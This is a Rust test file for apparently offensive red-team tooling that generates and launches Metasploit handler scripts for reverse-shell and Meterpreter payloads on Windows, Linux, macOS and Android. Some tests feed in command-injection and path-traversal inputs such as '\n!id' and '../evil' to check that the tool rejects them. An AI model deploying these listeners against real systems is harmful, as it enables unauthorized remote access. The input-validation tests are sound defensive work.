mod common;

use std::fs;
use std::os::unix::fs::PermissionsExt;

use common::{home, sha256, Home};
use thetustrat::config::{Config, RunContext};
use thetustrat::error::FatratError;
use thetustrat::listener::{check_name, render_rc, write_rc, ListenerSpec, MCP_SAFE};
use thetustrat::spec::{Lhost, RouteId};
use thetustrat::verify::ArtifactKind;

const X64: &str = "use exploit/multi/handler\nset PAYLOAD windows/x64/meterpreter/reverse_tcp\nset LHOST 10.0.0.5\nset LPORT 4444\nset ExitOnSession false\nrun -z\n";

fn rc(payload: &str, lhost: &str, lport: u16, exit_on_session: bool) -> String {
    format!(
        "use exploit/multi/handler\nset PAYLOAD {payload}\nset LHOST {lhost}\nset LPORT {lport}\n\
         set ExitOnSession {exit_on_session}\nrun -z\n"
    )
}

fn spec(route: RouteId, lhost: &str, lport: u16) -> ListenerSpec {
    ListenerSpec::new(route, lhost.parse().unwrap(), lport, false)
}

#[test]
fn renders_the_golden_rc() {
    assert_eq!(
        render_rc(&spec(RouteId::WindowsX64Exe, "10.0.0.5", 4444)).unwrap(),
        X64
    );
    let bash = ListenerSpec::new(RouteId::CmdSh, "h.example".parse().unwrap(), 1, true);
    assert_eq!(
        render_rc(&bash).unwrap(),
        rc("cmd/unix/reverse_bash", "h.example", 1, true)
    );
    assert_eq!(
        render_rc(&spec(RouteId::AndroidApkRaw, "10.0.0.5", 4444)).unwrap(),
        rc("android/meterpreter/reverse_tcp", "10.0.0.5", 4444, false)
    );
    // Compile-time contract: the MCP layer must never spawn msfconsole (stdio hijack + `!` shell escape).
    const _: () = assert!(!MCP_SAFE);
}

#[test]
fn rejects_injection_free_payloads_and_bad_names() {
    // Parse, don't validate: an injected LHOST never becomes a `Lhost` value.
    for lhost in ["10.0.0.5\n!cmd", "!cmd", "-x", "a b"] {
        assert!(lhost.parse::<Lhost>().is_err(), "{lhost:?}");
    }
    let mut s = spec(RouteId::WindowsX64Exe, "10.0.0.5", 4444);
    s.payload = "windows/x64/meterpreter/reverse_https".into();
    assert!(
        matches!(render_rc(&s), Err(FatratError::Spec { ref field, .. }) if field == "/payload")
    );
    s.payload = "windows/x64/meterpreter/reverse_tcp\n!id".into();
    assert!(render_rc(&s).is_err());
    s.payload = "windows/x64/meterpreter/reverse_tcp".into();
    s.lport = 0;
    assert!(matches!(render_rc(&s), Err(FatratError::Spec { ref field, .. }) if field == "/lport"));

    for name in ["../evil", "a/b", "a\\b", ".hidden", "-x", "", "a b"] {
        assert!(
            matches!(check_name(name), Err(FatratError::Spec { ref field, .. }) if field == "/name"),
            "{name:?}"
        );
    }
    assert!(check_name("rev_tcp_4444").is_ok());
}

#[test]
fn profile_path_is_a_single_rc_token() {
    let mut s = spec(RouteId::WindowsX64Http, "10.0.0.5", 8080);
    for path in ["/tmp/p\n!id", "!p", "-p", "/tmp/a b/p"] {
        s.profile = Some(path.into());
        let err = render_rc(&s).unwrap_err();
        assert!(
            matches!(err, FatratError::Spec { ref field, .. } if field == "/profile"),
            "{path:?}: {err}"
        );
    }
    s.profile = Some("/etc/msf/lab.profile".into());
    let rc = render_rc(&s).unwrap();
    assert!(
        rc.contains("set MALLEABLEC2 /etc/msf/lab.profile\nrun -z\n"),
        "{rc}"
    );
}

#[test]
fn write_rc_publishes_a_verified_text_artifact() {
    let home = home();
    let ctx = RunContext::new(&home.path, &Config::defaults(&home.path)).unwrap();
    let artifact = write_rc(&ctx, &spec(RouteId::OsxMacho, "10.0.0.5", 4444), "macho").unwrap();
    assert_eq!(artifact.kind, ArtifactKind::Text);
    assert_eq!(
        artifact.path,
        fs::canonicalize(home.path.join("output/listeners/macho.rc")).unwrap()
    );
    let text = rc("osx/x64/shell_reverse_tcp", "10.0.0.5", 4444, false);
    assert_eq!(fs::read_to_string(&artifact.path).unwrap(), text);
    assert_eq!(artifact.bytes, Some(text.len() as u64));
    assert_eq!(artifact.sha256, Some(sha256(text.as_bytes())));
    assert!(matches!(
        write_rc(&ctx, &spec(RouteId::OsxMacho, "10.0.0.5", 4444), ".."),
        Err(FatratError::Spec { ref field, .. }) if field == "/name"
    ));
}

fn msfconsole_stub(home: &Home) {
    let bin_dir = home.path.join("tools/msfconsole/bin");
    fs::create_dir_all(&bin_dir).unwrap();
    let bin = bin_dir.join("msfconsole");
    fs::write(
        &bin,
        format!(
            "#!/bin/sh\n\
             if [ \"$1\" = \"--version\" ]; then echo \"Framework Version: 6.4.0-dev\"; exit 0; fi\n\
             printf '%s\\n' \"$@\" > '{home}/msf-argv.txt'\n\
             /bin/cat \"$3\" > '{home}/msf-cat.txt'\n\
             echo '[*] Started reverse TCP handler'\n\
             echo '[-] stub note' >&2\n",
            home = home.path.display()
        ),
    )
    .unwrap();
    fs::set_permissions(&bin, fs::Permissions::from_mode(0o755)).unwrap();
}

#[test]
fn launch_runs_the_msfconsole_stub_with_the_written_rc() {
    let home = home();
    msfconsole_stub(&home);
    let (out, json) = home.json(&[
        "listen",
        "windows_x64_exe",
        "--lhost",
        "10.0.0.5",
        "--lport",
        "4444",
        "--name",
        "rev",
        "--launch",
    ]);
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let path = json["artifact"]["path"].as_str().unwrap();
    assert_eq!(
        path,
        fs::canonicalize(home.path.join("output/listeners/rev.rc"))
            .unwrap()
            .to_str()
            .unwrap()
    );
    assert_eq!(fs::read_to_string(path).unwrap(), X64);
    assert_eq!(home.read("msf-cat.txt"), X64);
    assert_eq!(home.read("msf-argv.txt"), format!("-q\n-r\n{path}\n"));
    assert_eq!(json["launched"]["exit"], 0);
    assert!(json["launched"]["stdout_tail"]
        .as_str()
        .unwrap()
        .contains("Started reverse TCP handler"));
    assert!(json["launched"]["stderr_tail"]
        .as_str()
        .unwrap()
        .contains("stub note"));
    let argv: Vec<&str> = json["argv"]
        .as_array()
        .unwrap()
        .iter()
        .map(|v| v.as_str().unwrap())
        .collect();
    assert_eq!(argv[1..], ["-q", "-r", path]);

    let manifest: serde_json::Value =
        serde_json::from_str(&fs::read_to_string(json["manifest"].as_str().unwrap()).unwrap())
            .unwrap();
    assert_eq!(manifest["tool_versions"]["msfconsole"], "6.4.0");
    assert_eq!(manifest["params"]["launch"], true);
    let recorded: Vec<&str> = manifest["artifacts"][0]["argv_redacted"]
        .as_array()
        .unwrap()
        .iter()
        .map(|v| v.as_str().unwrap())
        .collect();
    assert_eq!(recorded[1..], ["-q", "-r", path]);
    assert_eq!(manifest["artifacts"][0]["sha256"], sha256(X64.as_bytes()));
}

#[test]
fn listen_json_returns_the_rc_path_without_launching() {
    let home = home();
    let (out, json) = home.json(&[
        "listen",
        "linux_x64_elf",
        "--lhost",
        "10.0.0.5",
        "--lport",
        "4444",
    ]);
    assert!(out.status.success());
    let path = json["artifact"]["path"].as_str().unwrap();
    assert_eq!(
        path,
        fs::canonicalize(home.path.join("output/listeners/linux_x64_elf_4444.rc"))
            .unwrap()
            .to_str()
            .unwrap()
    );
    let text = rc("linux/x64/shell_reverse_tcp", "10.0.0.5", 4444, false);
    assert_eq!(fs::read_to_string(path).unwrap(), text);
    assert_eq!(json["artifact"]["kind"], "TEXT");
    assert_eq!(json["artifact"]["sha256"], sha256(text.as_bytes()));
    assert!(json["launched"].is_null());
    let manifest = fs::read_to_string(json["manifest"].as_str().unwrap()).unwrap();
    assert!(
        manifest.contains("\"msfconsole\": \"unknown\""),
        "{manifest}"
    );

    let home = common::home();
    let (out, json) = home.json(&[
        "listen",
        "linux_x64_elf",
        "--lhost",
        "10.0.0.5",
        "--lport",
        "4444",
        "--exit-on-session",
        "--dry-run",
    ]);
    assert!(out.status.success());
    assert_eq!(
        json["rc"],
        rc("linux/x64/shell_reverse_tcp", "10.0.0.5", 4444, true)
    );
    assert!(json["artifact"]["sha256"].is_null());
    assert!(!home.path.join("output/listeners").exists());

    let (out, json) = home.json(&[
        "listen",
        "linux_x64_elf",
        "--lhost",
        "10.0.0.5",
        "--lport",
        "4444",
        "--name",
        "../evil",
    ]);
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(json["code"], "spec");
    assert_eq!(json["field"], "/name");
    assert!(!home.path.join("output/listeners").exists());
}
